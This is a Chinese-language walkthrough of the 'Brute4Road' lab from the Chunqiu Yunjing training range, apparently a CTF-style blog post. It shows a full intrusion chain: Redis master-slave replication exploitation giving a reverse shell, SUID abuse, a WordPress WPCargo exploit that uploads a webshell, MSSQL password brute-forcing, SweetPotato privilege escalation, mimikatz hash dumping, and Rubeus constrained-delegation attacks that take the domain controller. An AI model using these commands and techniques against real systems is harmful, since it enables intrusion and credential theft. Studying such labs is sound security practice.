---
title: "春秋云境——Brute4Road"
date: 2025-08-27 15:24:37
category: "内网渗透"
tags: ["春秋云境", "Redis", "WordPress", "MSSQL", "约束性委派"]
description: "春秋云境 Brute4Road 靶场渗透复现：Redis 主从复制拿外网权限、base64 SUID 提权、WPCargo CVE-2021-25003、MSSQL 爆破提权及域内约束性委派接管域控。"
---

# flag01（外网）
fscan扫描  
``` bash
start infoscan
39.98.125.87:22 open
39.98.125.87:21 open
39.98.125.87:6379 open
39.98.125.87:80 open
[*] alive ports len is: 4
start vulscan
[*] WebTitle http://39.98.125.87       code:200 len:4833   title:Welcome to CentOS
[+] ftp 39.98.125.87:21:anonymous 
[+] Redis 39.98.125.87:6379 unauthorized file:/usr/local/redis/db/exp.so
```
看到Redis未授权访问漏洞  
redis版本：  
``` bash
39.98.125.87:6379> info
# Server
redis_version:5.0.12
```
参考文章：[Redis系列漏洞总结](https://www.freebuf.com/articles/web/249238.html)  
可以打Redis主从复制（这边来来回回重启了好几次靶机）  
```bash
root@hcss-ecs-657b:/var/www/html/redis-rogue-server-master# python3 redis-rogue-server.py --rhost 39.99.147.95 --lhost ip --lport 8888 --exp exp.so
```
```bash
root@hcss-ecs-657b:~# nc -lvp 2333
Listening on 0.0.0.0 2333
Connection received on 39.99.147.95 46100
whoami
redis
find / -perm -u=s -type f 2>/dev/null
/usr/sbin/pam_timestamp_check
/usr/sbin/usernetctl
/usr/sbin/unix_chkpwd
/usr/bin/at
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/chage
/usr/bin/base64
/usr/bin/umount
/usr/bin/su
/usr/bin/chsh
/usr/bin/sudo
/usr/bin/crontab
/usr/bin/newgrp
/usr/bin/mount
/usr/bin/pkexec
/usr/libexec/dbus-1/dbus-daemon-launch-helper
/usr/lib/polkit-1/polkit-agent-helper-1
```
看到一个base64的suid提权  
读一下flag01（/home/redis/flag/flag01）
``` bash
cat flag01
cat: flag01: Permission denied
base64 "flag01" | base64 --decode
 ██████                    ██              ██  ███████                           ██
░█░░░░██                  ░██             █░█ ░██░░░░██                         ░██
░█   ░██  ██████ ██   ██ ██████  █████   █ ░█ ░██   ░██   ██████   ██████       ░██
░██████  ░░██░░█░██  ░██░░░██░  ██░░░██ ██████░███████   ██░░░░██ ░░░░░░██   ██████
░█░░░░ ██ ░██ ░ ░██  ░██  ░██  ░███████░░░░░█ ░██░░░██  ░██   ░██  ███████  ██░░░██
░█    ░██ ░██   ░██  ░██  ░██  ░██░░░░     ░█ ░██  ░░██ ░██   ░██ ██░░░░██ ░██  ░██
░███████ ░███   ░░██████  ░░██ ░░██████    ░█ ░██   ░░██░░██████ ░░████████░░██████
░░░░░░░  ░░░     ░░░░░░    ░░   ░░░░░░     ░  ░░     ░░  ░░░░░░   ░░░░░░░░  ░░░░░░ 


flag01: flag{f8709717-6cb0-4090-b49f-c21803b1aa5f}
```

# flag02（内网穿透）  
传个fscan然后stoaway内穿后，配置一下proxifier然后fscan扫一下内网  
```
172.22.2.7 已控制
172.22.2.18 又一个WordPress站点
172.22.2.3 DC
172.22.2.16 MSSQLSERVER
```
wpscan扫WordPress站点：  
``` bash
[+] wpcargo
 | Location: http://172.22.2.18/wp-content/plugins/wpcargo/
 | Last Updated: 2025-07-23T01:11:00.000Z
 | [!] The version is out of date, the latest version is 8.0.2
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 6.x.x (80% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://172.22.2.18/wp-content/plugins/wpcargo/readme.txt
```
这里找到一个洞 https://github.com/biulove0x/CVE-2021-25003  
``` bash
python3 WpCargo.py -t http://172.22.2.18/

############################################
# @author : biulove0x                      #
# @name   : WP Plugins WPCargo Exploiter   #
# @cve    : CVE-2021-25003                 #
############################################

[-] http://172.22.2.18/wp-content/wp-conf.php => Uploaded!
```
然后蚁剑连接:  
![alt text](/images/image5.png)  
发现数据库用户密码泄露：  
![alt text](/images/image3.png)  
我们连接一下得到flag02：  
![alt text](/images/image7.png)  

# flag03  
![alt text](/images/image8.png)  
拿个密码字典    
还记得172.22.2.16 MSSQLSERVER，用这个字典爆破一下    
```bash
└─$ ./fscan -h 172.22.2.16 -m mssql -pwdf ~/Infiltration/Brute4Road/password.txt

   ___                              _    
  / _ \     ___  ___ _ __ __ _  ___| | __ 
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <    
\____/     |___/\___|_|  \__,_|\___|_|\_\   
                     fscan version: 1.8.4
-m  mssql  start scan the port: 1433
start infoscan
172.22.2.16:1433 open
Open result.txt error, open result.txt: permission denied
[*] alive ports len is: 1
start vulscan
[+] mssql 172.22.2.16:1433:sa ElGNkOiC
Open result.txt error, open result.txt: permission denied                                             
已完成 1/1
[*] 扫描结束,耗时: 45.115317073s
```
用MDUT连接一下  
![alt text](/images/image9.png)  
甜土豆提权  
![alt text](/images/image10.png)
拿到flag03：`flag03: flag{a9c318af-975d-407c-9b6a-4ae611dfb155}`  
# flag04  
剩余主机：172.22.2.3 DC  
![alt text](/images/image.png)  
发现开启3389端口（远程桌面服务）
我们创建一个用户并将其加入本地管理组  
```bash
C:/Users/Public/SweetPotato.exe -a "net user test ****** /add"
C:/Users/Public/SweetPotato.exe -a "net localgroup Administrators test /add"
```
然后rdp登陆一下  
传mimikatz和Rubeus.exe  
mimikatz抓域登录hash  
`sekurlsa::logonpasswords`
``` bash
 msv :
         [00000003] Primary
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * NTLM     : d38301bec53c167cb6fd7a991b58aef0
         * SHA1     : 408bbcb6f33843f21db540e76d73063ac2c81656
        tspkg :
        wdigest :
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER$
         * Domain   : xiaorang.lab
```
打约束性委派攻击  
```
Rubeus.exe asktgt /user:MSSQLSERVER$ /rc4:d38301bec53c167cb6fd7a991b58aef0 /domain:xiaorang.lab /dc:DC.xiaorang.lab /nowrap
Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:CIFS/DC.xiaorang.lab /dc:DC.xiaorang.lab /ptt /ticket:doIFmjCCBZagAwIBBaEDAgEWooIEqzCCBKdhggSjMIIEn6ADAgEFoQ4bDFhJQU9SQU5HLkxBQqIhMB+gAwIBAqEYMBYbBmtyYnRndBsMeGlhb3JhbmcubGFio4IEYzCCBF+gAwIBEqEDAgECooIEUQSCBE0F2yzJNmHU/0Rxmn+kY7gu6qHsRkzX/hspQdEE/jkK9Maey97JJKN4tJ8UGLlequ2og9YiwyYBQNTS4+k7kIMS7wItgTfQxmAFmUbBaqglE1cc88A/y0ZQ2plmU8NCkt84nHn9yRxQKMlH8iTO+uqQ90zSz0d16r0RQs3GrVH5ho6An1eyw94MbJY4g3gMb05WhqIQVA9PjDHcG98hOuaXky0q3tpbPDvb9OBSE3PSoZ1PRwoXYv9nEjW3I0bvYooY9sTHzBobJs3Muj+dj2EmtHqAC2sVa3qOGsO8p0totzeShoaNtk5HBYxLE7defbchjpd5DQdQuE4ePBSyW/fPXvytkKm0o3pr4p36Qno8TVyIsDXgv930tsbx62h+JClyYwKDfRwZ4QtFPRyc8oT75EInmKDdaY313ii1AIKgsI1xG1Eme2Y/LanZIpzqUvzaKexBGKLoh9u4UY4G0ZJXJJ6+pRM2BXD3bZPQYKeehfW/BlLVF6OwKJoBDg0arRPq59DKP085Ku28AtHg+4+Y+sRwyuTawVCR5Z8VX1OcQDLrHG5XJxfc1X4Pyd//ciF99AYAdxzzCA+MZAZ0Kqanz8WibIResqbOugW78reF1KIkfVE6VCocYteDlljm5zeEiPlbQK8UH8jdHAhlG6yGGA8AZNfr2Mlf1S09jADVC3/hY+qWAXcYslfppiBzkUZ9HkLi3VfxrWgj31WnRj796UUFeASLh+D6W/TM5iRdS6021mqw8dkK03MMhsTqQ69lLwWce/UljMdLLbu1dYS8M/c25rmOz7hGRecie8LCvO55D2gk2bHGcrbTWkbARq2E9a4zMWuIipl3Tqyzkb8R07wCBOYAP9rT/KVjLMO5dWgu/nXizsxwQJHfTV5/xmlrwUEL2c+4ZV71RTFz2uide9WmpFOlL8+ogUuOTRLOg/wTPdYsYbEj+34rEZ0x0ODxTr+tFAdPjJpkyZj+JaxO5aVQ87rYp9ZLs6DNJ8ZhhwsUAwVJmsP7BGJAittmc0beFty3la1pXiTM07rcLyk8e466YzlzYJc6CSBrKnoim2ad6CBksa+68BSwFGg5EZZ3fbf00AR66Wm3u22WmmnDR5DG6kvZzF3g7aI+k7KtqPKd2dHa/r6+oA6uI/wUascwDZaFTDwQ2UelGcP/SfRdwJtN9h5eCyqNfhfxqFMGoi2795VDIGDXeTgIqP35gSPQOoNeRPMvFfRGAG5+Cx5YVKvulcDhZWSVOVfV7BzEPHhaFseC4sx+BUoVwMHtBeplaXXBx7Q5WeEijEYsAgf9DxPtNWP/vHutP1WdJUtZSQw/Y3IxUyv7w3603VUMgRuhlmJ3x5eDOt6uPYv9s8hq3vb6nxjkRUZHp8AnvymVz00h29AlXyR2CS50gnRj8MpatRnh6iMMqCfKxEXx4vYuFMnEEP8mrRUuwttwvSL3rALSpqyL7bQNirXsdTSjgdowgdegAwIBAKKBzwSBzH2ByTCBxqCBwzCBwDCBvaAbMBmgAwIBF6ESBBAJZSeEXg1TX29J0uxieXeLoQ4bDFhJQU9SQU5HLkxBQqIZMBegAwIBAaEQMA4bDE1TU1FMU0VSVkVSJKMHAwUAQOEAAKURGA8yMDI1MDgyNzEzMjM1NVqmERgPMjAyNTA4MjcyMzIzNTVapxEYDzIwMjUwOTAzMTMyMzU1WqgOGwxYSUFPUkFORy5MQUKpITAfoAMCAQKhGDAWGwZrcmJ0Z3QbDHhpYW9yYW5nLmxhYg==
```
然后我们能访问域控的文件了  
拿到flag04：  
```bash
type \\DC.xiaorang.lab\C$\Users\Administrator\flag\flag04.txt
flag04: flag{af3a55d8-808d-4095-82d9-00f2a4213900}
```
